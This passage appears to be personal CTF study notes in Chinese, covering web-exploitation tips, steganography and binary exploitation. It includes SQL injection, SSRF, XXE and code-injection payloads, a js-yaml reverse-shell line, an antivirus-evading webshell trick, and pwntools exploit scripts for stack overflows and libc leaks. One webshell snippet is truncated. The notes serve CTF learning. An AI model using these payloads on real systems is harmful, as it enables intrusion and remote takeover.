if(preg_match('/^[a-z0-9_]*$/isD',$a)){    show_source(__FILE__);
}
else{    $a('',$b);
}
```

```livecodeserver
- a=\create_function
- b=}system('你想执行的命令');/*
```

117. sql有回显的时候，不能用注释符号的时候，可以用sql中的字符运算’username’:”0’+ascii(substr((select * from flag) from “+str(i+1)+” for 1))+’0”
118. ssrf中有限制长度的时候，可以用0 0在linux系统中会解析成127.0.0.1在windows中解析成0.0.0.0
119. `http://sudo.cc` 就是指向127.0.0.1
120. POST请求要加上`Content-Type: application/x-www-form-urlencoded`
121. 要爆破url参数可以用arjun工具爆破
122. windows文件上传特性（绕过）

```clean
### 一下字符放在最后在上传到服务器后会自动删除 但是检测文件名的时候还在
空格  . ::$DATA  %00截断(php < 5.3.34)
```

123. 过滤字母数字要用无字母数字的webshell
     payload:

```
<?php
                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                  ?>')` 114514起到一个🫆的作用
```

![|500](./images/06.webp)

然后确保上传文件被执行一次，就可以使用稳定的马子
127. 宽子节注入适用于字符编码为 GBK 。原理是当单引号被过滤，会被转义成`\'`, 可以输入`%df` 因为这GBK编码下，`\%df`是一个合法的字符就可以让单引号不被转义
128. ssrf漏洞一般只存在get请求中，所以如果想发送数据要用gopher协议 如 `gopher://ip:port/_METHOD /file HTTP/1.1 http-header&body`

```nix
gopher://127.0.0.1:80/_POST /flag.php HTTP/1.1
Host: 127.0.0.1:80
Content-Type: application/x-www-form-urlencoded
Content-Length: 36

key=00f001523d0b955749ea5e3b0ca09b5f
```

129. 在向服务器发送请求时，首先浏览器会进行一次 URL解码，其次服务器收到请求后，在执行curl功能时，进行第二次 URL解码。
130. 题目给了提示，curl会跟踪302跳转，这个点主要用于参数长度或内容有限制的时候，可以通过302跳转来实现ssrf。例如，限制了url长度，那么可以在自己的vps或者靶机上，上传构造好的（Location: gopher://xxxxxxxx）跳转页面，然后直接访问跳转页面，即可实现ssrf。
131. SVN是一个开放源代码的版本控制系统。在使用SVN管理本地代码过程中，会自动生成一个名为.svn的隐藏文件夹，其中包含重要的源代码信息。 利用工具是<https://github.com/kost/dvcs-ripper> 可以利用.svn/entries文件，获取到服务器源码
132. 文件上传系统，使用tar解压保留软链接的特性实现任意文件读取
      ln -s ../../filesystem/adminconfig.lock link
      tar cf link.tar link

```mipsasm
上传后tar包将自动解压并保留原始的软链接，此时重新下载link文件即可获得adminconfig.lock
这题是用在有上传和下载功能，并且过滤了后缀名
133. 在旧版本的 js-yaml 中 load() 函数支持解析并执行 JavaScript 函数。通过构造特殊的 YAML 语法，可以让 js-yaml 在解析时执行任意的 JavaScript 代码。
- Yaml.load():将yaml数据反序列化成一个Java对象
- Yaml.dump():将Java对象序列化成yaml
```

```nix
{
"password": "hArd_Pa@s5_wd",
"slogon": "---js\nprocess.mainModule.constructor._load('child_process').execSync('bash -c \"bash -i >& /dev/tcp/<ip>/<port> 0>&1\"')\n---"
}
```

134. 绕过字母waf可以使用url编码
135. json长度限制可以用嵌套的键值对

```scilab
'{"name": {"))))))) or 1=1 limit 1 offset 9-- +":"test"}}'
```

136. 得到hex先反转再解密
137. 已知  order by 、from  后面不可跟’1’，这属于语法错误，但是union select后面可以跟闭合语句，因此需要在最后加一个union select语句

```n1ql
0'union/**/select/**/1,2,group_concat(x)/**/from/**/(select/**/1/**/as/**/x/**/union/**/select/**/*/**/from/**/ctftraining.flag)a/**/union/**/select/**/1,2,3/**/'1
```

138. flask的题目中防止因为后续操作而崩溃

```stylus
__import__('flask').current_app.view_functions[a]=lambda:""
```

139. php可以执行命令的函数system，passthru()，exec()，pcntl_exec，shell_exec()函数，反引号`` ^item-1
140. intval函数传入数组时，不关数组中的内容，只要是非空就返回1，转换小数不遵循四舍五入

```apache
1）当某个数字被过滤时，可以使用它的 8进制/16进制来绕过；比如过滤10，就用012（八进制）或0xA（十六进制）。
2）对于弱比较（a==b），可以给a、b两个参数传入空数组，使弱比较为true。
3）当某个数字被过滤时，可以给它增加小数位来绕过；比如过滤3，就用3.1。
4）当某个数字被过滤时，可以给它拼接字符串来绕过；比如过滤3，就用3ab。（GET请求的参数会自动拼接单引号）
5）当某个数字被过滤时，可以两次取反来绕过；比如过滤10，就用~~10。
6）当某个数字被过滤时，可以使用算数运算符绕过；比如过滤10，就用 5+5 或 2*5。
```

141.

```autoit
preg_replace(string $pattern, string $replacement, string $subject)
- $pattern: 要搜索的正则表达式模式。
- $replacement: 用于替换的字符串。
- $subject: 要搜索和替换的原始字符串。
```

第一个参数后面可以添加一些修饰符，比如/i表示不区分大小写匹配，/e表示把第二个参数当作php代码来执行
`GET：a=/test/e&b=system('cat /flag')&c="just test"`
142. ngx.req.get_uri_args存在参数溢出漏洞，只要输入100个参数，在101个参数时，就无法对攻击者构造的参数进行安全检查
143.

```livecodeserver
Range: bytes=[start]-[end]
允许客户端指定需要获取的资源字节范围，实现断点续传和分块下载功能。
```

用来绕过输出限制
144. `[!+[]+!+[]+!+[]]+(![]+[])[!+[]+!+[]+!+[]]]()[+[]])[+[]]+[!+[]+!+[]+!+[]+!+[]+!+[]+!+[]+!+[]]+([][[]]+[])[!+[]+!+[]])` 这种格式的代码放在f12的控制台中运行得到flag
145. sql注入如果测试出回显的字段不在最后一个 where和from条件要放在最后
`1' UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()#`
146. 命令执行中如果封号被过滤，可以用?>绕过
147. moectf的xxe漏洞题payload

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE ctf [
    <!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=flag.txt">
]>
<输出>&xxe;</输出>
```

xxe 过滤file协议的时候要用其他的协议 比如这里的filter 最后输出要根据题目的回显确定标签，这里的`<输出>`

![](./images/07.webp)

148. 当flag在php文件的时候，用lfi看不到源码，要尝试用其他协议
 `php://filter/read=convert.base64-encode/resource=flag.php`
149. webshell有过滤的时候eval可以替换成@assert 然后用图片合成免杀马
 `copy /b image.jpg + shell.php webshell.jpg` ^item-2
150. sql注入中两个注释`#` `--` 都被过滤的时候，可以用组合的方式绕过`-%23-`
151. sql注入有用group_concat(convert(table_name using gbk)) 转换编码
152. 如果文件上传处的校验后缀是用strrchr函数，这个函数是获取最后一次出现某个字符及之后的内容。那可以用双后缀，比如1.php.jpg 再加00截断来绕过 ^ksd3
153. 文件包含题目 自动加上后缀的可以用data协议直接插入php代码执行 让后缀没用
154. 各种webshell 包括无字母数字等 [无字母数字webshell总结](https://cn-sec.com/archives/980618.html)
155. windows下找flag的命令： `findstr /S /I /M "flag" C:\*`
156. 删除后缀名可以用双写后缀绕过
157. flask-unsign
158. jwt格式有三段组成
159. 请求的数据 没有思路的时候可以试试改变请求方式成POST CIF web 2025 Mr.Chatbot
160. 有debug字样的网页可能存在命令注入 尝试用’ | 等闭合执行命令 bp 主动扫描
161. 在网页中的js 查看有没有什么api路由有多余的信息
162. ssti xxe等的python和java 的 payload [http://gosecure.github.io](http://gosecure.github.io/)
163. php中的intval 的第二个参数表示转换的禁止，如果是0表示自动识别 比如0开始是8进制 0x开头是16进制
164. 正则表达式的一些知识：
\d: 匹配任意**数字**
\s: 匹配任意**空白字符** (包括空格、制表符、换行符等)。
165. 按钮被禁止，查看源代码 找到对应的禁止逻辑节点 然后删除节点
166. 修改UA头的格式是 xx/版本号
167. # [LFI2RCE via PHP_SESSION_UPLOAD_PROGRESS](https://book.hacktricks.wiki/zh/pentesting-web/file-inclusion/via-php_session_upload_progress.html#lfi2rce-via-php_session_upload_progress)
168. 在 Node.js 的 Express 框架中，解析 URL 参数有一个特性：**如果同一个参数名出现了两次，它会变成一个数组。**  called parameter type confusion
169. JavaScript 的 `.includes()` 方法**字符串的 .includes()**：是做**子字符串匹配** **数组的 .includes()**：是做**精确元素匹配**。
170. ImageMagick 7.1.0-51 漏洞很多 CVE-2022-44268

## MISC

1 压缩包的文件头是 50 4B 03 04
2 LSB题目用stegsolve工具 的data extract 选RGB 红绿蓝 0
stegsolve功能 ： LSB隐写 单图异或 GIF分帧 双图分析
3 F5隐写工具 F5-stgeanography
4 宽高不对用010editor修改 分别对应第二行的1-4 和 5-8位 修改后面的三位 用misc下面cbc这个脚本找到正确的宽高 (正确的cbc由stegslove中的CBC)
5 SMTP (Simple Mail Transfer Protocol) 即简单邮件传输协议，是用于在邮件服务器之间发送和接收电子邮件的标准协议。通常在TCP端口25、465或587上
6 出现base64编码的前面是按顺序出现的字母表说明是换表base加密 如`xyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789` 把这个cyberchef解密就可以。在这是示例中base64表还没有提供完整，要自己补充完整`xyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/abcdefghijklmnopqrstuvw`
7 有出现全角和半角字符可以考虑半角全角字符隐写，可以[网站](https://holloway.nz/steg/)在这解密
8 如果都是空白可能是零宽度字符隐写 可以在[https://darkside.com.au/snow/解密](https://darkside.com.au/snow/%E8%A7%A3%E5%AF%86)
9 wireshark中 要过滤流 `tcp and !(tcp contains "fake")` 追踪流之后，可以在右下角选择不同的流
10 图片隐写问题一般思路

```asciidoc
**1. 查看图片的属性是否藏了东西，一定要使用能够查看exif信息的工具，PNG格式的话使用TweakPNG等工具判断是否存在PNG宽高隐写**
**2. 使用010 Editor、strings等工具发现插入隐藏信息**
**3. 使用StegSolve、zsteg等工具发现隐写隐藏信息**
**4. 使用binwalk、foremost等工具提取隐藏信息**
**5. 使用steghide、盲水印提取等工具提取特定工具隐藏信息，如果有提示最好，没有提示只能一个个尝试了，注意jpeg和png等不同格式的图片文件使用的工具也不一样**
**jpeg：steghide——outguess——**
**png：zsteg——cloacked-pixel——BlindWaterMark-master——kindred-adds/BlindWaterMarkplus**
```

11 sstv 用rxsstv工具 并且要用vac来虚拟声卡[rxsstv](../%E5%B7%A5%E5%85%B7%E7%AC%94%E8%AE%B0/%E5%B7%A5%E5%85%B7%E5%BA%94%E7%94%A8.md#rxsstv)
12 音频分析用audasity之后得到一个声道的morse密码 短的代表.长一点是-间隔是/

![](./images/08.webp)

13 在流量分析找到图片的题目中找到图片所在的瘤然后打开Portable Network Graphics 右键显示分组字节 就能看到图片

![](./images/09.webp)

这题还用了我的世界中的**标准银河字母** [dcode](https://www.dcode.fr/standard-galactic-alphabet)
14 有关png数据块的问题用到[pngcheck](../%E5%B7%A5%E5%85%B7%E7%AC%94%E8%AE%B0/%E5%B7%A5%E5%85%B7%E5%BA%94%E7%94%A8.md#pngcheck)分析出不正常的数据块后，用python中的zlib解压

```python
import zlib

import binascii

IDAT = binascii.unhexlify("789CCBCD4F4D2E49ABCE30744971CD8B0F3089CCF14F7489F7F4D3F54C3109A90500A8D00A5F")

result = binascii.hexlify(zlib.decompress(IDAT))

print(result)
```

这里png一个idat块4位大小 4位类型 用这个脚本的时候只要复制里面的数据

![|500](./images/10.webp)

15 “锟斤拷” 的成因是 Unicode 的替换字符（Replacement Character，�）于 UTF-8 编码下的结果 `EF BF BD` 重复，在 GBK 编码中被解释为汉字 “锟斤拷”（`EF BF BD EF BF BD`）。

![](./images/11.webp)

先用gbk编码 再用utf-8解释

## PWN

# 栈基础

![|500](./images/12.webp)

栈和栈帧示意图
bss段 保存未初始化的全局变量和局部静态变量 data保存已初始化的…… Text保存可执行的机器代码
32位通过栈来传参，跳过4个字节 64位通过寄存器和栈来传参，顺序是 rdi rsi rdx rcx r8 r9 栈
ebp是栈底指针 esp是栈顶指针
字节序分为大端序和小端序

![](./images/13.webp)

缓冲区溢出在栈上，就叫栈溢出 把ebp占用一部分，直到return的地址

## ROP

![](./images/14.webp)

# ret2text

通过栈溢出，控制返回的地址，控制程序的执行流
例题

```c
int dog()
{
  char s; // [esp+Fh] [ebp-9h]

  puts("Hungry!!!");
  puts("This puppy needs to eat a few bones?");
  gets(&s);
  return puts("Woof!!!");
}
```

因为有gets函数，所以有栈溢出，把栈的9个字节填满再填满ebp就是返回的地址
然后发现有一个getshell的函数 找到这个函数地址，作为返回的地址

```python
from pwn import *

io = process('./woof')

padding = 13

get_shell_addr = 0x0804859b

payload = b'a' * padding + p32(get_shell_addr)

io.sendline(payload)

io.interactive()
```

# ret2text

原理，当代码中没有刚才那种可以获取权限的后门函数 只有一个system函数在其他地方有”/bin/sh” 把他们拼接一下就可以得到shell
例题2

```c
ssize_t function(void)
{
  _BYTE buf[128]; // [rsp+0h] [rbp-80h] BYREF

  return read(0, buf, 0x200uLL);
}
```

告诉我们举例栈底80字节 然后找到system的地址和binbash的地址 要把这两个拼在一起
因为这个是64位的程序需要寄存器来传参，所以用ROPgedget来找pop和ret相关的 找到rdi的地址
在这里ret是**从栈中弹出** 地址，所以我们传入payload的顺序是rdi地址，binbash地址 最后是system函数的地址

```python
from pwn import *

io = process('./x64')

padding = 0x80 + 8

system_addr = 0x400560

binsh_addr = 0x601060

rdi_addr = 0x00000000004007e3

payload = b'a' * padding + p64(rdi_addr) + p64(binsh_addr) + p64(system_addr)

io.sendline(payload)
io.interactive()
```

# ret2shellcode

shellcode是用户完成某种功能的汇编代码，常见功能就是获取目标的shell

![](./images/15.webp)

先用垃圾数据填充栈，然后在bss段写入shellcode，最后在返回的地址写上shellcode的地址
例题 Easy_Shellcode

```c
ssize_t Start()
{
  _BYTE buf[104]; // [esp+0h] [ebp-68h] BYREF

  init();
  write(1, "Please Input:\n", 0xEu);
  read(0, &str, 0x100u);
  puts("What,s your name ?:");
  return read(0, buf, 0x100u);
}
```

第一次输入到bss段 第二次输出到buf里面，存在栈溢出
所以把shellcode放在bss然后通过栈溢出来执行这个地址的内容

### 栈上的shellcode

前提是nx（栈不可执行）保护关闭，程序会把栈的地址输出，接受程序输出的栈地址，然后想栈中输入shellcode
用栈溢出去访问shellcode的地址然后得到shell
例题 getshell

```cpp
int __cdecl main(int argc, const char **argv, const char **envp)
{
  __int16 v4; // [rsp+0h] [rbp-70h]
  __int16 v5; // [rsp+2h] [rbp-6Eh]
  int v6; // [rsp+4h] [rbp-6Ch]
  __int64 v7; // [rsp+8h] [rbp-68h]
  int v8; // [rsp+60h] [rbp-10h]
  int v9; // [rsp+64h] [rbp-Ch]

  setvbuf(stdin, 0LL, 2, 0LL);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stderr, 0LL, 2, 0LL);
  v4 = 0;
  v5 = 0;
  v6 = 0;
  memset(&v7, 0, 0x58uLL);
  v8 = 0;
  printf("%p\n", &v4, &v9, 0LL);
  gets(&v4);
  return 0;
}
```

通过v4传递shellcode 然后通过栈溢出，再访问到v4的地址 v4地址从输出得到 用recvline就可以

![](./images/16.webp)

```python
from pwn import *
#io = process('./pwn2')
io = remote('1.95.36.136', 2148)

padding = 0x70 + 8

v4_addr = int(io.recvline()[:-1],16)

context.update(os = 'linux' , arch = 'amd64')
shellcode = asm(shellcraft.amd64.sh())
payload = shellcode.ljust(padding,b'a') + p64(v4_addr)

io.sendline(payload)

io.interactive()
```

# ret2libc

![](./images/17.webp)

### got表和plt表

##### 1. **GOT 表（全局偏移表）**

- GOT 存储了**动态链接库函数的真实地址**。
- 程序在调用动态库函数时，先通过 GOT 找到真正的地址。
- 在程序加载时，GOT 表的条目最开始存的不是函数的真实地址，而是指向 PLT 中的代码，等函数真正被调用时，动态链接器会填充 GOT 表，使其指向正确的函数地址。

##### 2. **PLT 表（过程链接表）**

- PLT 负责**间接调用动态链接的函数**，主要用于**延迟绑定（Lazy Binding）**。
- 当程序第一次调用动态库函数时，PLT 会先跳转到一个解析器（动态链接器），然后填充 GOT 表，并把真正的函数地址存进去。
- 之后的调用就会直接通过 GOT 表找到真实的函数地址，提高效率。

##### **总结**

- **GOT：存储动态链接库函数的真实地址**
- **PLT：在函数第一次调用时，负责解析地址并填充 GOT**

### 实操

![](./images/18.webp)

x32 payload结构 需要payload构造栈结构来泄漏地址和拼shell
例题：Game

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int buf; // [esp+Ch] [ebp-Ch]

  buf = 0;
  init();
  puts("Do you play game?");
  read(0, &buf, 3u);
  getchar();
  if ( !strcmp((const char *)&buf, b) )
    function();
  else
    printf("Okay, excuse me.");
  return 0;
}

int function()
{
  int result; // eax
  char buf; // [esp+Ch] [ebp-6Ch]

  memset(&buf, 0, 0x64u);
  puts("Do you think playing games will affect your learning?");
  read(0, &buf, 3u);
  getchar();
  if ( !strcmp(&buf, b) )
    result = star();
  else
    result = puts("Thank you very much.");
  return result;
}
int star()
{
  char s; // [esp+Ch] [ebp-6Ch]

  memset(&s, 0, 0x64u);
  puts("I think the same as you!");
  gets(&s);
  return puts(&s);
}
```

b的内容是yes
用gdb开始调试，然后在main断点，根据代码，然后输入yes，yes， 在start函数里面有gets函数，用200个字符让栈炸
找到非法地址`Invalid address 0x64413764`

```python
from pwn import *
#io = process('./Game')
io = remote('1.95.36.136', 2137)

elf = ELF('Game')

puts_plt = elf.plt['puts'] # 找到puts的plt
puts_got = elf.got['puts']
print(hex(puts_got)) # 0x804a020
star_addr = 0x080485F4

payload = 112*b'a' + p32(puts_plt) + p32(star_addr) + p32(puts_got)

padding = 112

io.sendlineafter(b'play game?\n',b'yes')
io.sendlineafter(b'your learning?\n',b'yes')
io.sendlineafter(b'as you!\n',payload)

io.recvline()

puts_real = u32(io.recv(4))
print("real:" + hex(puts_real))

libc = ELF('./libc.so')

libc_base = puts_real - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))

payload1 = b'a' * padding + p32(system_addr) + p32(0xdeadbeef) + p32(binsh_addr)

io.sendline(payload1)
io.interactive()
```

这里要先打印出puts的实际地址，变成16位取后面的三位，然后取libcdata中找到对应的so下载下来，然后用这个库执行
在32位程序中，这里先用plt + 返回地址 + got（参数 因为32位用栈传参
但是64位中 先要获取rdi地址，然后用参数 + plt（函数 + 返回地址
64位例题： sleep

```c
__int64 fun()
{
  char v1; // [rsp+0h] [rbp-70h]

  printf("Do you often stay up late ???");
  puts("Please cherish every second of sleeping time !!!");
  gets(&v1);
  return 0LL;
}
```

没有system函数，没有binsh的字段，由于还是动态链接，所以先用gets函数栈溢出，获取puts的真实地址，然后引入system和binsh
用cyclic 生成200个长度字符串搞炸之后，找到rbp的地址 然后用cyclic -l 这个地址（取后8位

```python
from pwn import *

io = remote('1.95.36.136', 2065)

libc = ELF('./lic.so')
elf = ELF('sleep')

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = 0x4006F6

padding = 112 + 8

rdi_pop_addr = 0x400783

payload = b'a' * padding + p64(rdi_pop_addr) + p64(puts_got) + p64(puts_plt) + p64(main_addr)

io.sendline(payload)

io.recvline()
puts_real = u64(io.recvline()[:-1].ljust(8,b'\x00'))
#print(puts_real)

libc_base = puts_real - libc.symbols['puts']
system_addr = libc_base + libc.symbols['system']
binsh_addr = libc_base + next(libc.search(b'/bin/sh'))
payload1 = b'a' * padding + p64(rdi_pop_addr) + p64(binsh_addr) + p64(system_addr) + p64(0xdeadbeef)

io.sendline(payload1)
io.interactive()
```

总的思路和上题不一样，区别是这里的返回地址是main函数，然后这里的传入payload的顺序是rdi + 参数 + 函数 + 返回地址

# ret2syscall

在 Linux 及其他类 Unix 系统中，程序通常使用 **库函数（如 `execve`）** 调用系统调用，而底层实际上是通过 `syscall` 指令完成的。
系统调用是操作系统提供给应用程序的一个接口 x86用int 0x80进行系统调用 amd64 用 syscall进行系统调用
execve函数执行的汇编函数

```
mov eax,0xb
mov ebx,["/bin/sh"]
mov ecx,0
mov edx,0
int 0x80
=> execve("/bin/sh",NULL,NULL)
```

## 返回导向编程 ROP

ROP 主要依赖**可执行文件或库中的指令片段**，这些片段通常以 **`ret` 结尾**，称为 **ROP Gadgets**，攻击者可以通过**控制栈上的返回地址**，让程序执行一系列精心构造的 Gadgets，从而实现任意代码执行。一般用于绕过DEP等安全保护‘

![](./images/19.webp)

### 🚀 **ROP 执行流程**

1. **找到可以控制栈的漏洞**（如缓冲区溢出）。
2. **覆盖返回地址**，指向 ROP Gadgets。
3. **构造 ROP 链**，让程序执行攻击者希望的操作（如 `execve("/bin/sh")`）。
4. **程序按照 ROP 链执行，完成攻击**。

## 🔹 **ret2syscall 的常见应用场景**

1. **没有 libc 的环境**（比如 `seccomp` 限制或者 `libc` 没有泄露）
2. **程序开启了 PIE，但我们可以控制寄存器**
3. **无法使用 ret2libc 技术（例如不能调用 `system()`）**
4. **ROP 链控制寄存器，使 `syscall` 执行关键的系统调用**
   例题

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int v4; // [esp+1Ch] [ebp-64h]

  setvbuf(stdout, 0, 2, 0);
  setvbuf(stdin, 0, 1, 0);
  puts("This time, no system() and NO SHELLCODE!!!");
  puts("What do you plan to do?");
  gets(&v4);
  return 0;
}
```

栈不可执行，也不能用ret2shellcode
用ida打开发现没有system函数 但是存在binsh
用ROPgadget 找到 eax edx ecx ebx的地址 还有 int0x80的地址
用gdb找到栈溢出的偏移量

```python
from pwn import *

io = process('./ret2syscall')

binsh_addr = 0x080be408
int_addr = 0x08049421
eax_addr =  0x080bb196
edx_ecx_ebx_addr = 0x0806eb90

padding = 112

payload = b'a' * padding + p32(eax_addr) + p32(0xb) + p32(edx_ecx_ebx_addr) + p32(0) + p32(0) + p32(binsh_addr) + p32(int_addr)

io.sendline(payload)

io.interactive()
```

# 格式化字符串漏洞fmt

## 是什么

格式化字符串漏洞（**Format String Vulnerability**）是一种由于 **不安全使用格式化函数**（如 `printf()`、`sprintf()`、`snprintf()`、`fprintf()` 等）导致的漏洞。它允许攻击者 **读写任意内存地址**，甚至**劫持程序控制流**。
程序没有对这些占位符做验证出 一般的printf有一个参数，但是如果没有这个参数，还是会打印出一个值

![|500](./images/20.webp)

这里没有提供参数的时候，它仍然以为调用它的父函数会按照约定将需要的参数全部压入栈中。因此，当printf希望访问第二个参数时，它仍然傻乎乎地认为首地址为ebp + 3 * sizeof(word)的字是第二个参数。这时，它输出的数据就是栈上的其他数据。

## 作用

- 使程序崩溃
  只有输入若干个%s就可以 不可能每个值都对应了合法的地址
- 查看栈内容
  依据C语言函数调用栈的规则，printf会默认：首地址为ebp + (2 + n) * sizeof(word)的字是第n个格式化参数。 （32位就是ebp + 4）
  那如果想获取首地址为ebp + 102 * sizeof(word)的字的值，是否意味着我们需要在字符串中写上100个占位符呢？这当然是不必要的。我们可以使用`100$`作为标记，告诉printf此处的占位符需要的参数是第100个格式化参数。如`%100$d、%100$c、%100$p`等。
- 查看任意地址内存
  要想获取任意地址的数据，我们需要先在栈上写入目标地址（有许多方法可以达到这一目的，需要根据题目的条件决定），随后将其作为%s的参数传入。这时，我们就能获取目标地址的数据。
- 写任意数据
  利用%n

用`%n$d` 就可以打印n个整数
%n 是**将当前已输出的字符数，写入到指定的内存地址**。

```c
#include <stdio.h>

int main() {
    int count = 0;
    printf("Hello, world!%n\n", &count);
    printf("Printed characters: %d\n", count); //13
    return 0;
}
```

综合例题 fmt + libc + overflow
一共有三个函数，要先用格式化字符串漏洞泄漏出cannary 然后用libc得到bash函数 最后用overflow执行

```c
//fmt
unsigned __int64 format()
{
  __int64 buf; // [rsp+0h] [rbp-30h]
  __int64 v2; // [rsp+8h] [rbp-28h]
  __int64 v3; // [rsp+10h] [rbp-20h]
  __int64 v4; // [rsp+18h] [rbp-18h]
  __int64 v5; // [rsp+20h] [rbp-10h]
  unsigned __int64 v6; // [rsp+28h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  buf = 0LL;
  v2 = 0LL;
  v3 = 0LL;
  v4 = 0LL;
  v5 = 0LL;
  read(0, &buf, 0x28uLL);
  printf((const char *)&buf, &buf);
  return __readfsqword(0x28u) ^ v6;
}

//leaklibc
unsigned __int64 leaklibc()
{
  int v0; // eax
  __int64 buf; // [rsp+0h] [rbp-30h]
  __int64 v3; // [rsp+8h] [rbp-28h]
  __int64 v4; // [rsp+10h] [rbp-20h]
  int v5; // [rsp+18h] [rbp-18h]
  __int16 v6; // [rsp+1Ch] [rbp-14h]
  unsigned __int64 v7; // [rsp+28h] [rbp-8h]

  v7 = __readfsqword(0x28u);
  buf = 0LL;
  v3 = 0LL;
  v4 = 0LL;
  v5 = 0;
  v6 = 0;
  read(0, &buf, 0x1EuLL);
  v0 = atoi((const char *)&buf);
  puts((const char *)v0);
  return __readfsqword(0x28u) ^ v7;
}

//overflow
unsigned __int64 overflow()
{
  __int64 buf; // [rsp+0h] [rbp-30h]
  __int64 v2; // [rsp+8h] [rbp-28h]
  __int64 v3; // [rsp+10h] [rbp-20h]
  __int64 v4; // [rsp+18h] [rbp-18h]
  __int64 v5; // [rsp+20h] [rbp-10h]
  unsigned __int64 v6; // [rsp+28h] [rbp-8h]

  v6 = __readfsqword(0x28u);
  buf = 0LL;
  v2 = 0LL;
  v3 = 0LL;
  v4 = 0LL;
  v5 = 0LL;
  read(0, &buf, 0x50uLL);
  return __readfsqword(0x28u) ^ v6;
}
```

断点设在read 然后查看栈 发现在rbp - 8的地方是在栈的第五个，因为是64位程序，所以要泄漏的地址在第11位

```apache
from pwn import *

io = remote("1.95.36.136", 2146)
elf = ELF("./pwn2")
io.recvuntil("go!\n")

io.recv()
### fmt
io.sendline(b'1')
#找到cannary地址
### read 断点400810
io.sendline(b"%11$p")
io.recvuntil(b"0x")
cannary = int(io.recv(16),16)

#leaklib

io.recvline()
io.sendline(b'2')
io.recv()
put_got = elf.got['puts']
io.sendline(str(put_got))
put_got = io.recvline()[:-1].ljust(8,b"\x00")
put_got = u64(put_got)
#print(hex(put_got))   0x7f529d1806a0

#overflow
base = put_got - 0x06f6a0
system = base + 0x0453a0
bash = base + 0x18ce57
rdi_pop_addr = 0x400a93

io.recvline()
io.sendline(b'3')
io.recv()

payload = b'a' * (0x30-8) + p64(cannary) + b'a' * 8

payload += p64(rdi_pop_addr) + p64(bash) + p64(system) + p64(0xdeadbeef)

io.sendline(payload)

io.interactive()
```

在不同的函数之间要用recvline() 和一个recv() 来把题目的消息接受掉 最后的overflow要拼接一个cannary leaklibc传入的参数要用str转换 最后payload要用p64 64位 顺序是参数 函数 返回地址 32位 函数 返回地址 参数

# 堆基础

如果把栈比做一个袋子，那么堆可以比作绳子， 用户申请一段 然后归还free
linux的进程虚拟地址空间

![|475](./images/21.webp)

![|450](./images/22.webp)

chunk是管理内存的单位
根据是否被使用可以分为两类

![|475](./images/23.webp)

prev_size 如果物理相邻的chunk是free的就表示它的大小 否则存钱一个chunk的数据
size 表示当前chunk的大小，包括chunk头
P flag 记录前一个chunk是否被分配 如果被分配就是1 如果free的就是0
fd pointer 在bin中指向下一个空闲的chunk
64位程序任何一个块大小都是0x10的倍数（最小的块是0x10） prev_size + user data两个字段
size的最后3位是0 所以最后一位是标志位
所以申请一个大小为x的堆块 真正申请到的大小为 x +0x80 并且进行0x10对齐后的大小 比如申请0x10 0x10 + 0x8 = 0x18 对齐 0x20

![|475](./images/24.webp)

为了快速分配 Glibc采用了多链表的方式管理堆 有很多bin
bin和内存回收相关 根据用户已经申请到的内存空间进行释放 来决定放到哪类bin去
分为4类 fast bin small bin large bin unsorted bin fastbin是单向链表 其他是双向‘
fastbin
在32位下 大小在16-64字节 <=0x80 不会堆free chunk进行合并

![|500](./images/25.webp)

 malloc会依次实现不同的分配方法 当所有空闲的chunk都无法满足的时候 会考虑top chunk
 free 将用户暂时不用的chunk回收给堆管理器 根据chunk大小来有限试图将free chunk 链入tcache或者fastbin 不满足链入unsorted bin
 fastbin `0x20`（32字节）至`0x80`（128字节） 共10个bin
 smallbin `0x20`（32字节）至`0x3f0`（1008字节）最大chunk的`size`字段为`0x3f0`（用户实际可用大小`0x3e0`，包含元数据后总大小为`0x3f0`）
 largebin `0x400`（1024字节）及以上可能触发堆扩展（`brk`或`mmap`），常见于大内存分配场景
 unsortedbin 临时缓存释放的chunk，无固定大小限制。- 接收所有非`fast bin`释放的chunk，包括`small`和`large`范围的chunk。
 **Tcache**bin `0x20`（32字节）至`0x410`（1040字节），每个线程独立缓存。
 **Chunk的`size`字段**：用户申请`0x20`字节，实际chunk大小为`0x30`（用户数据`0x20` + 头尾元数据`0x10`）

## UAF

free之后没有清空指针
例题: heap_Easy_Uaf

```c
int __cdecl main(int argc, const char **argv, const char **envp)
{
  int choice; // [rsp+4h] [rbp-Ch]
  unsigned __int64 v5; // [rsp+8h] [rbp-8h]

  v5 = __readfsqword(0x28u);
  init();
  while ( 1 )
  {
    Menu();
    choice = 0;
    puts("Please Choice!");
    __isoc99_scanf("%d", &choice);
    switch ( choice )
    {
      case 1:
        Add_Emo();
        break;
      case 2:
        Del_Emo();
        break;
      case 3:
        Edit_Emo();
        break;
      case 4:
        Pri_Emo();
        break;
      case 5:
        Are();
        break;
      default:
        return 0;
    }
  }
}
```

菜单题
最后是在are函数中得到flag

```c
int __cdecl Are()
{
  int result; // eax
  int size; // [rsp+4h] [rbp-1Ch] BYREF
  char *a; // [rsp+8h] [rbp-18h]
  char *b; // [rsp+10h] [rbp-10h]
  unsigned __int64 v4; // [rsp+18h] [rbp-8h]

  v4 = __readfsqword(0x28u);
  a = (char *)malloc(0x68uLL);
  strcpy(a, "Flag");
  free(a);
  size = 0;
  puts("Please Input Chunk size :");
  __isoc99_scanf("%d", &size);
  getchar();
  b = (char *)malloc(size);
  puts("Please Input Content : ");
  gets(b);
  result = strncmp(a, "Flag", 4uLL);
  if ( !result )
    return system("/bin/sh");
  return result;
}
```

